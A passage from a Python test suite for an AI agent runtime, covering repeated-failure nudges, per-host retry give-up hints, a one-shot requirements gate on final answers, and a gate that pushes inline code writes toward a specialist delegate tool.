    tool_msgs = [m for msgs in seen for m in msgs if m.get("role") == "tool"]
    return out, tool_msgs


def test_failure_nudge_at_threshold_with_delegate_hint():
    """The live bench failure mode: the same solver rebuilt and segfaulting
    over and over. From the 3rd consecutive same-signature failure the tool
    result carries a strategy-change hint — pointing at specialist.delegate when
    the specialist is actually reachable in this run."""
    script = [_tc("code.run", "{}"), _tc("code.run", "{}"), _tc("code.run", "{}"),
              _final("gave up")]
    out, msgs = _crash_rt(script, [_SEGV, _SEGV, _SEGV],
                          extra_real={"specialist.delegate": _StubTool("specialist.delegate")})
    assert out["status"] == "ok"
    hinted = [m["content"] for m in msgs if "consecutive executions failed" in m["content"]]
    assert hinted, "no escalation hint after 3 identical crashes"
    assert "specialist.delegate" in hinted[-1]


def test_failure_nudge_resets_on_success():
    script = [_tc("code.run", "{}"), _tc("code.run", "{}"), _tc("code.run", "{}"),
              _tc("code.run", "{}"), _tc("code.run", "{}"), _final("done")]
    out, msgs = _crash_rt(script, [_SEGV, _SEGV, (0, ""), _SEGV, _SEGV])
    assert out["status"] == "ok"
    assert not any("consecutive executions failed" in m["content"] for m in msgs)


def test_failure_nudge_resets_on_new_signature():
    """Two crashes of one kind, then a different error: the count restarts —
    a model that changed approach must not be nagged."""
    script = [_tc("code.run", "{}"), _tc("code.run", "{}"), _tc("code.run", "{}"),
              _tc("code.run", "{}"), _final("done")]
    out, msgs = _crash_rt(script, [_SEGV, _SEGV, (1, "NameError: x"),
                                   (1, "NameError: y")])
    assert out["status"] == "ok"
    assert not any("consecutive executions failed" in m["content"] for m in msgs)


def test_failure_nudge_disabled_with_zero():
    script = [_tc("code.run", "{}"), _tc("code.run", "{}"), _tc("code.run", "{}"),
              _tc("code.run", "{}"), _final("done")]
    out, msgs = _crash_rt(script, [_SEGV] * 4, failure_nudge_after=0)
    assert out["status"] == "ok"
    assert not any("consecutive executions failed" in m["content"] for m in msgs)


# ---- hard tool ERRORS are tracked for every tool, not just the exec     ----
# ---- allowlist (live: 14 identical job.status polls for a non-existent  ----
# ---- job — polling tools are near-dup-exempt by design)                 ----

class _FakePoll:
    """job.status stand-in: fails with a hard tool ERROR (status='error'),
    the way polling a job that never existed fails. poll_safe=True like the
    real tool — exempt from the duplicate-call guard by design, so the
    failure nudge is the only guard that can catch this loop."""
    private = False
    poll_safe = True
    name = "job.status"

    def __init__(self, errors):
        self.errors = list(errors)

    def needs_confirmation(self, args, ctx): return False

    def to_openai_schema(self):
        return {"type": "function", "function": {"name": self.name, "description": "",
                                                 "parameters": {}}}

    async def execute(self, args, ctx):
        err = self.errors.pop(0) if self.errors else None
        if err is not None:
            return ToolResult(status="error", tool_name=self.name,
                              result=None, error=err)
        return ToolResult(status="ok", tool_name=self.name,
                          result={"state": "done"})


def _poll_rt(script, errors, **lg):
    reg = _Registry([], real={"job.status": _FakePoll(errors)})
    rt, seen = _runtime(reg, script)
    rt._poll_safe = {"job.status"}  # the fake runtime skips poll_safe discovery
    rt.config["loop_guard"] = {"max_rejections": 6, **lg}
    out = asyncio.run(rt.run("poll loop", work_root=tempfile.mkdtemp(),
                             is_admin=True))
    tool_msgs = [m for msgs in seen for m in msgs if m.get("role") == "tool"]
    return out, tool_msgs


class _PollStateTool(_FakePoll):
    def __init__(self, states):
        super().__init__([])
        self.states = list(states)

    async def execute(self, args, ctx):
        state = self.states.pop(0) if len(self.states) > 1 else self.states[0]
        return ToolResult(status="ok", tool_name=self.name,
                          result={"state": state})


def _poll_states_rt(script, states):
    reg = _Registry([], real={"job.status": _PollStateTool(states)})
    rt, _ = _runtime(reg, script)
    rt._poll_safe = {"job.status"}
    events = []

    async def on_event(ev):
        events.append(ev)

    out = asyncio.run(rt.run("poll loop", work_root=tempfile.mkdtemp(),
                             is_admin=True, on_event=on_event))
    return out, events


def test_terminal_polls_advance_stall_ladder():
    out, events = _poll_states_rt(
        [_tc("job.status", "{}")] * 3 + [_final("done")],
        ["succeeded"] * 3)
    assert out["status"] == "ok"
    assert any(e["type"] == "stall_check" for e in events), \
        "a finished job has nothing left to wait for"


def test_running_to_terminal_transition_only_stalls_on_terminal_polls():
    out, events = _poll_states_rt(
        [_tc("job.status", "{}")] * 5 + [_final("done")],
        ["running", "running", "succeeded", "succeeded", "succeeded"])
    assert out["status"] == "ok"
    stall = [e for e in events if e["type"] == "stall_check"]
    assert len(stall) == 1 and stall[0]["data"]["turns"] == 2


def test_terminal_poll_detection_covers_job_list():
    from runtime.loop import _terminal_job_poll

    def result(payload):
        return ToolResult(status="ok", tool_name="job.list", result=payload)

    assert _terminal_job_poll("job.list", result({"jobs": [
        {"state": "succeeded"}, {"state": "failed"}]}))
    assert not _terminal_job_poll("job.list", result({"jobs": [
        {"state": "succeeded"}, {"state": "running"}]}))
    assert not _terminal_job_poll("web.search", result({"state": "succeeded"}))


def test_failure_nudge_hard_error_any_tool():
    """job.status is in neither failure_nudge_tools nor near_dup_tools — but
    a hard error is never productive signal, so 3 identical failures still
    earn the strategy hint."""
    script = [_tc("job.status", '{"job_id":"job-x"}'),
              _tc("job.status", '{"job_id":"job-x"}'),
              _tc("job.status", '{"job_id":"job-x"}'),
              _final("gave up")]
    out, msgs = _poll_rt(script, ["no such job: job-x"] * 3)
    assert out["status"] == "ok"
    hinted = [m["content"] for m in msgs
              if "will keep failing" in m["content"]]
    assert hinted, "no escalation hint after 3 identical hard errors"
    assert "job.status" in hinted[-1]


def test_failure_nudge_hard_error_resets_on_success():
    """A successful poll between errors resets the count — legit polling of
    a real job must never be nagged."""
    script = [_tc("job.status", "{}"), _tc("job.status", "{}"),
              _tc("job.status", "{}"), _tc("job.status", "{}"),
              _tc("job.status", "{}"), _final("done")]
    out, msgs = _poll_rt(script, ["no such job: a", "no such job: a",
                                  "no such job: b", "no such job: b"])
    # errors 1-2 share a signature, then a DIFFERENT error restarts — no hint
    assert out["status"] == "ok"
    assert not any("will keep failing" in m["content"] for m in msgs)

    script = [_tc("job.status", "{}"), _tc("job.status", "{}"),
              _tc("job.status", "{}"), _tc("job.status", "{}"),
              _tc("job.status", "{}"), _final("done")]
    out, msgs = _poll_rt(script, ["no such job: a", "no such job: a",
                                  None, "no such job: a", "no such job: a"])
    # error, error, SUCCESS, error, error — the success breaks the streak
    assert out["status"] == "ok"
    assert not any("will keep failing" in m["content"] for m in msgs)


# ---- requirements gate: a final answer with open [must] todos bounces once ----

from tools.agent.todos import TodosTool


def _req_rt(script):
    reg = _Registry([], real={"todos": TodosTool()})
    rt, seen = _runtime(reg, script)
    out = asyncio.run(rt.run("requirements test", work_root=tempfile.mkdtemp()))
    return out, seen


def _fresh_bounces(seen):
    """Requirements-bounce messages in the transcript. The fake model keeps
    references to the one growing message list, so every seen entry shows the
    same final state — a one-shot gate leaves exactly ONE bounce in it."""
    if not seen:
        return []
    return [m for m in seen[-1]
            if "Requirements check" in str(m.get("content"))]


def test_requirements_gate_bounces_open_must():
    """The gaia-dc22a632 failure mode: research done, format requirement
    never applied at the final answer. The open [must] bounces the finish;
    the model verifies, closes the item, and only then answers."""
    script = [
        _tc("todos", json.dumps({"action": "set", "items": [
            {"title": "[must] Spell out all numbers in the answer"}]})),
        _final("FINAL ANSWER: 500 Things to Eat"),
        _tc("todos", json.dumps({"action": "update", "id": 1, "status": "done",
                                 "note": "spelled out"})),
        _final("FINAL ANSWER: Five Hundred Things to Eat"),
    ]
    out, seen = _req_rt(script)
    assert out["status"] == "ok"
    assert "Five Hundred" in out["answer"]
    bounces = _fresh_bounces(seen)
    assert len(bounces) == 1
    assert "Spell out all numbers" in bounces[0]["content"]


def test_requirements_gate_ignores_should_nice():
    """Only [must] blocks — [should]/[nice] are wishes, not gates."""
    script = [
        _tc("todos", json.dumps({"action": "set", "items": [
            {"title": "[should] cite sources"},
            {"title": "[nice] add trivia"}]})),
        _final("clean answer"),
    ]
    out, seen = _req_rt(script)
    assert out["status"] == "ok" and out["answer"] == "clean answer"
    assert not _fresh_bounces(seen)


def test_requirements_gate_one_shot():
    """A second final with the [must] STILL open goes through — the gate
    nudges once, it never traps the run."""
    script = [
        _tc("todos", json.dumps({"action": "set", "items": [{"title": "[must] x"}]})),
        _final("first attempt"),
        _final("second attempt — accepted despite open must"),
    ]
    out, seen = _req_rt(script)
    assert out["answer"] == "second attempt — accepted despite open must"
    assert len(_fresh_bounces(seen)) == 1


# ---- requirements LIST (separate from todos): no artificial todo items ----

def test_requirements_list_bounces_open_must():
    """The dc22a632 rerun failure mode: the model never made a [must] TODO —
    requirements live in their own list now. A requirements-only call (no
    action) with an open [must] bounces the final exactly like a [must] todo;
    dropping the requirement lets the answer through."""
    script = [
        _tc("todos", json.dumps({"requirements": [
            "[must] Spell out all numbers in the answer"]})),
        _final("FINAL ANSWER: 500 Things to Eat"),
        _tc("todos", json.dumps({"requirements": []})),
        _final("FINAL ANSWER: Five Hundred Things to Eat"),
    ]
    out, seen = _req_rt(script)
    assert out["status"] == "ok"
    assert "Five Hundred" in out["answer"]
    bounces = _fresh_bounces(seen)
    assert len(bounces) == 1
    assert "Spell out all numbers" in bounces[0]["content"]


def test_requirements_list_should_nice_dont_block():
    script = [
        _tc("todos", json.dumps({"requirements": [
            "[should] cite sources", "[nice] add trivia"]})),
        _final("clean answer"),
    ]
    out, seen = _req_rt(script)
    assert out["status"] == "ok" and out["answer"] == "clean answer"
    assert not _fresh_bounces(seen)


def test_requirements_list_no_artificial_todos():
    """A requirements-only update must not create todo items — the lists are
    separate by design (no fake todos for pure output requirements). The tool
    result echo shows both lists."""
    script = [
        _tc("todos", json.dumps({"requirements": ["[should] be brief"]})),
        _final("done"),
    ]
    out, seen = _req_rt(script)
    assert out["status"] == "ok"
    tool_results = [str(m.get("content")) for m in seen[-1]
                    if m.get("role") == "tool"]
    assert any('"requirements": ["[should] be brief"]' in c
               and '"items": []' in c for c in tool_results)


def test_requirements_render_section():
    """The per-turn re-injection carries the requirements list so compaction
    can't take it away — and stays empty when both lists are empty."""
    from runtime.todos import TodoList
    tl = TodoList()
    assert tl.render() == ""
    tl.apply({"requirements": ["[must] spell numbers in words"]})
    text = tl.render()
    assert "REQUIREMENTS" in text and "[must] spell numbers in words" in text
    assert "TODO LIST" not in text
    tl.apply({"action": "set", "items": [{"title": "do x"}]})
    text = tl.render()
    assert "TODO LIST" in text and "REQUIREMENTS" in text
    # bad payloads never crash the tool path
    assert tl.apply({"requirements": "not a list"})["status"] == "error"
    assert tl.apply({})["status"] == "error"


def test_goal_criterion_seeds_requirement_and_gates():
    """A /goal run carries its 'done when' in run_overrides (web/goals.py);
    the loop seeds it as an open [must] requirement harness-side — a
    premature final bounces once against the criterion, and the model
    dropping it after verification lets the answer through."""
    reg = _Registry([], real={"todos": TodosTool()})
    script = [
        _final("turn progress, goal not met"),                 # premature finish
        _tc("todos", json.dumps({"requirements": []})),        # verified → drop
        _final("criterion verifiably met"),
    ]
    rt, seen = _runtime(reg, script)
    out = asyncio.run(rt.run(
        "goal turn", work_root=tempfile.mkdtemp(),
        run_overrides={"goal": {"declarations": [],
                                "criterion": "all tests pass"}}))
    assert out["status"] == "ok"
    bounces = _fresh_bounces(seen)
    assert len(bounces) == 1
    assert "DONE WHEN: all tests pass" in bounces[0]["content"]
    assert out["open_must"] == []


def test_goal_open_must_reported():
    """A goal turn that ends with DONE WHEN still open reports it in the
    result — the supervisor logs the unverified finish (web/goals.py)."""
    reg = _Registry([], real={"todos": TodosTool()})
    script = [_final("partial"), _final("partial again — one-shot gate passed")]
    rt, _ = _runtime(reg, script)
    out = asyncio.run(rt.run(
        "goal turn", work_root=tempfile.mkdtemp(),
        run_overrides={"goal": {"declarations": [],
                                "criterion": "all tests pass"}}))
    assert out["status"] == "ok"
    assert out["open_must"] == ["[must] DONE WHEN: all tests pass"]


def test_exactness_demand_seeds_verification_requirement():
    """The council-vote eval failure: an explicit accuracy demand ("this
    needs to be exact — don't just guess") got a single-shot answer in 65s.
    The demand now seeds a [must] verification requirement harness-side —
    the premature final bounces, the model verifies, then answers."""
    reg = _Registry([], real={"todos": TodosTool(),
                              "council.vote": _WriteTool("council.vote")})
    script = [
        _final("2"),                                   # premature single guess
        _tc("council.vote", "{}"),                     # the forced verification
        _tc("todos", json.dumps({"requirements": []})),
        _final("3 — verified by vote"),
    ]
    rt, seen = _runtime(reg, script)
    out = asyncio.run(rt.run(
        "How many times does the letter 'r' appear in the word 'strawberry'? "
        "This needs to be exact — don't just guess.",
        work_root=tempfile.mkdtemp()))
    assert out["status"] == "ok"
    bounces = _fresh_bounces(seen)
    assert len(bounces) == 1
    assert "Exactness demanded" in bounces[0]["content"]
    assert "council.vote self-consistency FIRST" in bounces[0]["content"]
    assert "or an independent recompute" not in bounces[0]["content"]
    assert out["answer"].startswith("3")


def test_exactness_gate_silent_without_demand():
    """No accuracy demand in the request → no seeded requirement, no bounce."""
    reg = _Registry([], real={"todos": TodosTool()})
    script = [_final("just an answer")]
    rt, seen = _runtime(reg, script)
    out = asyncio.run(rt.run("what is the capital of France?",
                             work_root=tempfile.mkdtemp()))
    assert out["status"] == "ok"
    assert _fresh_bounces(seen) == []


def test_output_spec_gate_seeds_requirement_and_bounces_premature_answer():
    """Explicit output-format rule ('without abbreviations') seeds a [must]
    asking for 2 synthetic OK/NOT examples; a premature answer bounces once."""
    reg = _Registry([], real={"todos": TodosTool()})
    script = [
        _final("St. Petersburg"),
        _tc("todos", json.dumps({"requirements": []})),
        _final("Saint Petersburg"),
    ]
    rt, seen = _runtime(reg, script)
    out = asyncio.run(rt.run(
        "Where were the specimens deposited? Just give me the city name "
        "without abbreviations.",
        work_root=tempfile.mkdtemp()))
    assert out["status"] == "ok"
    bounces = _fresh_bounces(seen)
    assert len(bounces) == 1
    assert "Output format (" in bounces[0]["content"]
    assert "without abbreviations" in bounces[0]["content"]
    assert "synthetic OK/NOT" in bounces[0]["content"]
    assert out["answer"] == "Saint Petersburg"
    assert out["open_must"] == []


def test_output_spec_detection_and_disable_flag():
    from runtime.run_setup import detect_output_spec, format_output_spec_requirement
    from runtime.todos import MAX_REQ, TodoList

    assert detect_output_spec("How many thousand hours would it take?") is not None
    assert detect_output_spec("Give the setting exactly as it appears in the heading.") is not None
    assert detect_output_spec("What is the complete title? Write numbers in plain text.") is not None
    assert detect_output_spec("Return a comma-separated list in alphabetical order.") is not None
    assert detect_output_spec("Output as valid JSON.") is not None
    assert detect_output_spec("What is the capital of France?") is None
    assert detect_output_spec("Fix the bug in parser.py") is None

    scale_req = format_output_spec_requirement("How many thousand hours would it take?")
    assert scale_req is not None
    assert "OK: 42" in scale_req and "NOT: 42000" in scale_req
    assert len(scale_req) <= MAX_REQ

    words_req = format_output_spec_requirement("Write numbers in plain text, comma-separated.")
    assert words_req is not None
    assert "OK: Twenty-Five, NOT: 25" in words_req
    assert len(words_req) <= MAX_REQ

    # MAX_REQ allows a [must] with synthetic OK/NOT examples without clipping
    tl = TodoList()
    long_req = (
        "[must] Output format (without abbreviations): before finalizing, "
        "write 2 synthetic OK/NOT examples — OK: Saint Louis, NOT: St. Louis; "
        "OK: Mount Rainier, NOT: Mt. Rainier — then verify and drop."
    )
    res = tl.apply({"requirements": [long_req]})
    assert res["status"] == "ok"
    assert tl.requirements == [long_req]

    # Disabling agent.output_spec_gate suppresses the Turn-0 seed and bounce
    reg = _Registry([], real={"todos": TodosTool()})
    script = [_final("St. Petersburg")]
    rt, seen = _runtime(reg, script)
    rt.config["agent"] = {"output_spec_gate": False}
    out = asyncio.run(rt.run(
        "Just give me the city name without abbreviations.",
        work_root=tempfile.mkdtemp()))
    assert out["status"] == "ok"
    assert _fresh_bounces(seen) == []


# ---- diminishing returns per host: varying args, same unreachable source ----

class _FlakyFetch:
    """web.fetch stand-in: fails or returns a thin shell depending on the URL."""
    name = "web.fetch"
    read_only = True
    private = False

    def needs_confirmation(self, args, ctx):
        return False

    def to_openai_schema(self):
        return {"type": "function", "function": {"name": self.name,
                "description": "", "parameters": {}}}

    async def execute(self, args, ctx):
        if "thin" in args["url"]:
            return ToolResult(status="ok", tool_name=self.name,
                              result={"content": "", "thin": True})
        if "healthy" in args["url"]:
            return ToolResult(status="ok", tool_name=self.name,
                              result={"content": "real page content"})
        return ToolResult(status="error", result=None, tool_name=self.name,
                          error="fetch failed: HTTP 403")


def _host_rt(script):
    reg = _Registry([], real={"web.fetch": _FlakyFetch()})
    rt, seen = _runtime(reg, script)
    out = asyncio.run(rt.run("fetch stuff", work_root=tempfile.mkdtemp()))
    return out, [str(m.get("content")) for m in seen[-1]
                 if m.get("role") == "tool"]


def test_host_give_up_hint():
    """The gaia-4b6bb5f7 pattern: every call has DIFFERENT args (the dup
    guards and the same-signature streak don't bite) but the same host keeps
    failing — from the 4th consecutive failure on, the result tells the
    model to stop retrying that source."""
    script = [_tc("web.fetch", json.dumps({"url": f"https://blocked.com/{p}"}))
              for p in ("alpha-report", "beta-report", "gamma-report",
                        "delta-report")]
    script.append(_final("gave up, reported the gap"))
    out, tool_msgs = _host_rt(script)
    assert out["status"] == "ok"
    assert not any("STOP retrying" in c for c in tool_msgs[:3])
    assert "blocked.com has now failed 4 times in a row" in tool_msgs[3]
    assert "STOP retrying" in tool_msgs[3]


def test_host_give_up_counts_thin_shells():
    """Thin content walls (login walls, JS stubs) count as failures too —
    that was half the Scribd loop."""
    script = [_tc("web.fetch", json.dumps({"url": f"https://walls.com/{p}-thin"}))
              for p in ("one", "two", "three", "four")]
    script.append(_final("done"))
    _, tool_msgs = _host_rt(script)
    assert "walls.com has now failed 4 times in a row" in tool_msgs[3]


def test_host_give_up_resets_on_success():
    """A healthy result from the host resets its counter — transient blips
    must not accumulate into a give-up."""
    script = [_tc("web.fetch", json.dumps({"url": u}))
              for u in ("https://flaky.com/one", "https://flaky.com/two",
                        "https://flaky.com/healthy-page",
                        "https://flaky.com/three", "https://flaky.com/four",
                        "https://flaky.com/five")]
    script.append(_final("done"))
    _, tool_msgs = _host_rt(script)
    assert not any("STOP retrying" in c for c in tool_msgs)


# ---- delegate gate: inline implementation while a coder specialist sits ----
# ---- unused earns a directive; enforce mode closes inline edits        ----

class _WriteTool:
    """fs.write/fs.edit stand-in: always succeeds."""
    private = False

    def __init__(self, name):
        self.name = name

    def needs_confirmation(self, args, ctx): return False

    def to_openai_schema(self):
        return {"type": "function", "function": {"name": self.name, "description": "",
                                                 "parameters": {}}}

    async def execute(self, args, ctx):
        return ToolResult(status="ok", tool_name=self.name,
                          result={"path": "x.py", "action": "written"})


class _DelegateProbe(_WriteTool):
    """specialist.delegate stand-in: records that it was called, returns ok."""

    def __init__(self):
        super().__init__("specialist.delegate")
        self.calls = 0

    async def execute(self, args, ctx):
        self.calls += 1
        return ToolResult(status="ok", tool_name=self.name,
                          result={"report": "child done"})


def _gate_rt(script, probe=None, specialist=True, extra_real=None, **lg):
    real = {"fs.write": _WriteTool("fs.write"),
            "fs.edit": _WriteTool("fs.edit")}
    if extra_real:
        real.update(extra_real)
    if probe is not None:
        real["specialist.delegate"] = probe
    rt, seen = _runtime(_Registry([], real=real), script)
    rt.config["loop_guard"] = {"max_rejections": 6, **lg}
    # These tests target the delegate/strength gates, not the final-answer
    # verify bounce — it would consume scripted turns. Tested separately.
    rt.config["agent"] = {**rt.config.get("agent", {}),
                          "verify_delegate_check": False}
    if specialist:
        # A configured coder alias makes delegation "route somewhere
        # stronger" without probing live slots (see delegate_ok).
        rt.config["tools"] = {"code": {"delegate": {"model": "coder-alias"}}}
    out = asyncio.run(rt.run("build the thing", work_root=tempfile.mkdtemp()))
    # seen snapshots alias the same growing message list — dedupe by object
    # identity so each tool message is asserted on exactly once.
    tool_msgs, ids = [], set()
    for msgs in seen:
        for m in msgs:
            if m.get("role") == "tool" and id(m) not in ids:
                ids.add(id(m))
                tool_msgs.append(m)
    return out, tool_msgs


def test_delegate_gate_nudges_at_threshold():
    """The live eval failure mode: the brain implements inline (17 edits, 0
    delegations) though its prompt says to delegate. From the 3rd inline
    write the tool result carries a delegate directive."""
    script = [_tc("fs.write", "{}"), _tc("fs.write", "{}"), _tc("fs.write", "{}"),
              _final("done")]
    out, msgs = _gate_rt(script, probe=_DelegateProbe())
    assert out["status"] == "ok"
    hinted = [m["content"] for m in msgs if "non-trivial coding" in m["content"]]
    assert len(hinted) == 1 and "specialist.delegate" in hinted[0]


def test_delegate_gate_silent_without_delegate_tool():
    """Runs whose toolset has no specialist.delegate (brain-variant evals, narrow
    chats) are never touched by the gate."""
    script = [_tc("fs.write", "{}"), _tc("fs.write", "{}"), _tc("fs.write", "{}"),
              _final("done")]
    out, msgs = _gate_rt(script, probe=None)
    assert out["status"] == "ok"
    assert not any("non-trivial coding" in m["content"] for m in msgs)


def test_delegate_gate_disarmed_by_delegate_call():
    """Once the brain delegates, the gate goes quiet — further inline edits
    (verify-fix loops on the child's report) are legitimate."""
    script = [_tc("fs.write", "{}"), _tc("specialist.delegate", "{}"),
              _tc("fs.write", "{}"), _tc("fs.write", "{}"), _final("done")]
    probe = _DelegateProbe()
    out, msgs = _gate_rt(script, probe=probe, delegate_nudge_after=2)
    assert out["status"] == "ok" and probe.calls == 1
    assert not any("non-trivial coding" in m["content"] for m in msgs)


def test_delegate_gate_enforce_rejects_first_write_then_disarms():
    """Hard mode, threshold 1: the FIRST inline write is rejected —
    delegate first, literally — and one specialist.delegate call reopens inline
    edits (verify-fix loops on the child's report stay legitimate)."""
    script = [_tc("fs.write", "{}"),          # rejected pre-exec (after=1)
              _tc("specialist.delegate", "{}"),     # disarms the gate
              _tc("fs.write", "{}"),          # executes again
              _final("done")]
    probe = _DelegateProbe()
    out, msgs = _gate_rt(script, probe=probe,
                         delegate_nudge_after=1, delegate_enforce=True)
    assert out["status"] == "ok" and probe.calls == 1
    contents = [m["content"] for m in msgs]
    rejected = [c for c in contents if "inline implementation is closed" in c]
    assert len(rejected) == 1
    oks = [m for m in msgs if m.get("name") == "fs.write"
           and '"action": "written"' in m["content"]]
    assert len(oks) == 1
    # enforce mode rejects at the threshold — no soft directive alongside
    assert not any("non-trivial coding" in c for c in contents)


def test_delegate_gate_enforce_allows_writes_below_threshold():
    """Threshold 3: two inline writes pass, the third is rejected."""
    script = [_tc("fs.write", "{}"), _tc("fs.write", "{}"),
              _tc("fs.edit", "{}"),            # rejected
              _tc("specialist.delegate", "{}"),
              _tc("fs.write", "{}"),           # ok again
              _final("done")]
    probe = _DelegateProbe()
    out, msgs = _gate_rt(script, probe=probe,
                         delegate_nudge_after=3, delegate_enforce=True)
    assert out["status"] == "ok" and probe.calls == 1
    rejected = [m["content"] for m in msgs
                if "inline implementation is closed" in m["content"]]
    assert len(rejected) == 1
    oks = [m for m in msgs if m.get("name") in ("fs.write", "fs.edit")
           and '"action": "written"' in m["content"]]
    assert len(oks) == 3


def test_delegate_gate_silent_without_specialist_route(monkeypatch):
    """specialist.delegate registered but routing nowhere (no configured coder,
    no live coding-strength specialist — the single-model install): the
    gate stays silent rather than forcing same-model child spawns."""
    import tools.model.catalog as catalog

    async def no_route(config, wanted):
        return None
    monkeypatch.setattr(catalog, "route_strength", no_route)
    script = [_tc("fs.write", "{}"), _tc("fs.write", "{}"), _tc("fs.write", "{}"),
              _final("done")]
    out, msgs = _gate_rt(script, probe=_DelegateProbe(), specialist=False,
                         delegate_nudge_after=1, delegate_enforce=True)
    assert out["status"] == "ok"
    assert not any("inline implementation is closed" in m["content"]
                   for m in msgs)
    assert not any("non-trivial coding" in m["content"] for m in msgs)


class _ShellTool:
    """code.run stand-in: always ok — the gate inspects the command string,
    not the result."""
    private = False

    def __init__(self, name="code.run"):
        self.name = name
        self.exec_count = 0

    def needs_confirmation(self, args, ctx): return False

    def to_openai_schema(self):
        return {"type": "function", "function": {"name": self.name, "description": "",
                                                 "parameters": {}}}

    async def execute(self, args, ctx):
        self.exec_count += 1
        return ToolResult(status="ok", tool_name=self.name,
                          result={"stdout": "done", "exit_code": 0})


def test_delegate_gate_counts_shell_writes():
    """The post-unification failure mode: brains implement via code.run
    (heredocs, redirects, sed -i) — the gate saw only fs.* tools and stayed
    silent (live: K2 + Ornith reps, 0 delegations). Shell writes must count."""
    script = [_tc("code.run", '{"command": "cat > a.py <<\'EOF\'\\nx = 1\\nEOF"}'),
              _tc("code.run", '{"command": "echo hello > b.txt"}'),
              _tc("code.run", '{"command": "sed -i s/a/b/ c.py"}'),
              _final("done")]
    out, msgs = _gate_rt(script, probe=_DelegateProbe(),
                         extra_real={"code.run": _ShellTool()})
    assert out["status"] == "ok"
    hinted = [m["content"] for m in msgs if "non-trivial coding" in m["content"]]
    assert len(hinted) == 1 and "specialist.delegate" in hinted[0]


def test_delegate_gate_ignores_readonly_shell():
    """grep/sort/uniq pipelines write nothing — RLM-style aggregation runs
    must NOT trip the gate (they are not implementation work)."""
    script = [_tc("code.run", '{"command": "grep -oE \'code=E[0-9]+\' app.log | sort | uniq -c | sort -rn"}'),
              _tc("code.run", '{"command": "grep -c WARN app.log && tail -5 app.log"}'),
              _tc("code.run", '{"command": "awk \'{print $3}\' app.log | sort -u"}'),
              _tc("code.run", '{"command": "make test > /dev/null 2>&1; echo $?"}'),
              _final("done")]
    out, msgs = _gate_rt(script, probe=_DelegateProbe(),
                         extra_real={"code.run": _ShellTool()})
    assert out["status"] == "ok"
    assert not any("non-trivial coding" in m["content"] for m in msgs)


def test_delegate_gate_enforce_rejects_shell_write():
    """Hard mode, threshold 1: the first shell WRITE command is rejected
    pre-exec; a specialist.delegate call reopens inline work."""
    shell = _ShellTool()
    script = [_tc("code.run", '{"command": "cat > a.py <<\'EOF\'\\nx = 1\\nEOF"}'),  # rejected
              _tc("specialist.delegate", "{}"),     # disarms
              _tc("code.run", '{"command": "echo ok > b.txt"}'),  # executes
              _final("done")]
    probe = _DelegateProbe()
    out, msgs = _gate_rt(script, probe=probe,
                         extra_real={"code.run": shell},
                         delegate_nudge_after=1, delegate_enforce=True)
    assert out["status"] == "ok" and probe.calls == 1
    rejected = [m["content"] for m in msgs
                if "inline implementation is closed" in m["content"]]
    assert len(rejected) == 1
    assert shell.exec_count == 1  # only the post-delegate command ran


def test_delegate_gate_counts_codecheck_shell_writes():
    """brain_mode=verify leaves the brain code.check as its only shell lane —
    and the tb-regex-log brain implemented straight through it (heredoc
    writes were invisible to the gate). code.check shell writes must count."""
    script = [_tc("code.check", '{"command": "cat > a.py <<\'EOF\'\\nx = 1\\nEOF"}'),
              _tc("code.check", '{"command": "echo hello > b.txt"}'),
              _tc("code.check", '{"command": "sed -i s/a/b/ c.py"}'),
              _final("done")]
    out, msgs = _gate_rt(script, probe=_DelegateProbe(),
                         extra_real={"code.check": _ShellTool("code.check")})
    assert out["status"] == "ok"
    hinted = [m["content"] for m in msgs if "non-trivial coding" in m["content"]]
    assert len(hinted) == 1 and "specialist.delegate" in hinted[0]


def _gate_rt_brain(script, probe=None, extra_real=None, mode="verify", **lg):
    """_gate_rt with the brain code gate ACTIVE (brain_mode=verify/dispatch +
    a coding-strength specialist preset in config) — escalation territory."""
    real = {"fs.write": _WriteTool("fs.write"),
            "fs.edit": _WriteTool("fs.edit")}
    if extra_real:
        real.update(extra_real)
    if probe is not None:
        real["specialist.delegate"] = probe
    rt, seen = _runtime(_Registry([], real=real), script)
    rt.config["budgets"] = {**rt.config["budgets"], "max_iterations": 12}
    rt.config["loop_guard"] = {"max_rejections": 20, **lg}
    rt.config["agent"] = {**rt.config.get("agent", {}),
                          "verify_delegate_check": False}
    rt.config["tools"] = {"code": {"delegate": {"model": "coder-alias"},
                                   "brain_mode": mode}}
    rt.config["models"] = {"slots": {"specialist": "sp"},
                           "presets": {"sp": {"strengths": ["coding"],
                                              "alias": "local-specialist"}}}
    out = asyncio.run(rt.run("build the thing", work_root=tempfile.mkdtemp()))
    tool_msgs, ids = [], set()
    for msgs in seen:
        for m in msgs:
            if m.get("role") == "tool" and id(m) not in ids:
                ids.add(id(m))
                tool_msgs.append(m)
    return out, tool_msgs


def test_brain_gate_escalates_soft_nudge_to_rejection():
    """The tb-regex-log lesson: the soft directive fired and the brain wrote
    4× PAST it, never delegating. With the brain gate active, write-like
    calls are REJECTED from twice the threshold on (delegate_escalate,
    default on); one specialist.delegate call disarms it."""
    script = [_tc("fs.write", "{}"), _tc("fs.write", "{}"), _tc("fs.write", "{}"),
              _tc("fs.write", "{}"), _tc("fs.write", "{}"),   # 5 ok, nudge from 3
              _tc("fs.edit", "{}"),                            # 6th: rejected
              _tc("specialist.delegate", "{}"),                # disarms
              _tc("fs.write", "{}"),                           # ok again
              _final("done")]
    probe = _DelegateProbe()
    out, msgs = _gate_rt_brain(script, probe=probe, delegate_nudge_after=3)
    assert out["status"] == "ok" and probe.calls == 1
    rejected = [m["content"] for m in msgs
                if "inline implementation is closed" in m["content"]]
    assert len(rejected) == 1
    oks = [m for m in msgs if m.get("name") in ("fs.write", "fs.edit")
           and '"action": "written"' in m["content"]]
    assert len(oks) == 6   # 5 pre-rejection + 1 after the delegate disarm
    assert any("non-trivial coding" in m["content"] for m in msgs)


def test_dispatch_gate_rejects_source_writes_from_first_call():
    """brain_mode=dispatch: the brain's fs.write/fs.edit into SOURCE files are
    rejected pre-exec with no threshold (dispatcher profile — plan/delegate/
    verify, never author code). Prose/config writes pass; one
    specialist.delegate call disarms. auto_delegate_after=0 keeps the test
    focused on the disarm mechanic — the auto-delegate hand-over has its own
    tests below."""
    script = [_tc("fs.write", '{"path": "app.py", "content": "x"}'),   # rejected
              _tc("fs.write", '{"path": "notes.md", "content": "x"}'),  # ok: prose
              _tc("fs.edit", '{"path": "Dockerfile"}'),                 # rejected
              _tc("specialist.delegate", "{}"),                         # disarms
              _tc("fs.write", '{"path": "app.py", "content": "y"}'),   # executes
              _final("done")]
    probe = _DelegateProbe()
